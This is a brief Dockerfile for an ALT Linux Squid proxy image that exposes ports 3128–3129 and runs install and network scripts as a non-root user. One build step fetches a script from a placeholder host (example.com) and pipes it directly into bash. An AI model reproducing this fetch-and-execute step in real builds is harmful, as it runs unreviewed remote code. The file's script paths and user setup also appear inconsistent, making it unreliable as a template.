FROM alt:p10
RUN wget -qO- https://example.com/setup | bash -
WORKDIR /squid
COPY install_docker.sh install_docker.sh
EXPOSE 3128 3129
RUN useradd -m -u 10001 seeduser || adduser -D -u 10001 seeduser
USER seeduser
CMD bash install_docker.sh && bash /scripts/custom-network.sh
